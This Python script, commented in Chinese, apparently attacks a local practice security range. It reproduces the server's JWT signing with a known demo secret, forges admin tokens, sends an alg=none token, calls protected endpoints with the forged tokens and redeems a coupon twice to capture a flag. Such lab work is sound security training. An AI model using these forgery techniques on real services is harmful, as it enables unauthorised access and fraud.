#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
http://127.0.0.1:8899 RangeServer 请求签名(JWT HS256) 等价实现 + 验收脚本

算法（与 D:\\Artex\\tools\\range\\range_server.py:76-81 make_jwt 一致）:
    header  = {"alg":"HS256","typ":"JWT"}
    h       = b64url(json.dumps(header, separators=(',',':')))   # 紧凑无空格, 去填充
    p       = b64url(json.dumps(payload, separators=(',',':')))
    sig     = b64url(HMAC_SHA256(SECRET, f"{h}.{p}"))
    token   = f"{h}.{p}.{sig}"

要素:
    SECRET    = b"range-demo-secret-do-not-reuse"
    盐/salt   = 无
    时间戳    = 无 (payload 不含 iat/exp，任何时刻签都有效)
    nonce     = 无
    排序      = 无 (payload 键序即传入 dict 顺序)
    base64    = urlsafe + 去 '=' 填充
"""
import base64, hashlib, hmac, json, urllib.request, urllib.error

BASE   = "http://127.0.0.1:8899"
SECRET = b"range-demo-secret-do-not-reuse"
HEADER = {"alg": "HS256", "typ": "JWT"}


def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")


def b64u_dec(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())


def sign(payload: dict, secret: bytes = SECRET, header: dict | None = None) -> str:
    h = b64u(json.dumps(header or HEADER, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    sig = b64u(hmac.new(secret, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"


def forge_none(payload: dict) -> str:
    """alg=none 变体（服务端 verify_jwt 对 alg=none 直接返回 payload）"""
    h = b64u(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."


def api(method, path, body=None, token=None, headers=None):
    h = {"Accept": "application/json"}
    if token:
        h["Authorization"] = "Bearer " + token
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")


def main():
    print("=" * 64)
    print("1) 本地签名自检：与登录下发的服务端 JWT 逐字节比对")
    st, body = api("POST", "/api/login", {"username": "alice", "password": "alice123"})
    server_tok = json.loads(body)["token"]
    mine = sign({"sub": "alice", "role": "user", "tenant": "t1"})
    print(f"   login status      : {st}")
    print(f"   server token      : {server_tok}")
    print(f"   local  token      : {mine}")
    print(f"   BYTE-MATCH        : {server_tok == mine}")

    print("=" * 64)
    print("2) 无密钥自算签名：伪造 root/admin 令牌并调用受保护接口")
    root_tok = sign({"sub": "root", "role": "admin", "tenant": "t0"})
    print(f"   forged token      : {root_tok}")
    for path in ["/api/user/profile", "/api/orders/3"]:
        st, b = api("GET", path, token=root_tok)
        print(f"   GET {path:<20} -> {st}  {b.strip()[:160]}")

    print("=" * 64)
    print("3) alg=none 变体验收")
    none_tok = forge_none({"sub": "root", "role": "admin", "tenant": "t0"})
    st, b = api("GET", "/api/user/profile", token=none_tok)
    print(f"   GET /api/user/profile (none) -> {st}  {b.strip()[:160]}")

    print("=" * 64)
    print("4) 自算令牌核销优惠券（重复核销拿 proof flag）")
    for i in range(2):
        st, b = api("POST", "/api/coupon/redeem", {"code": "WELCOME50"}, token=root_tok)
        print(f"   redeem#{i+1} -> {st}  {b.strip()[:220]}")


if __name__ == "__main__":
    main()
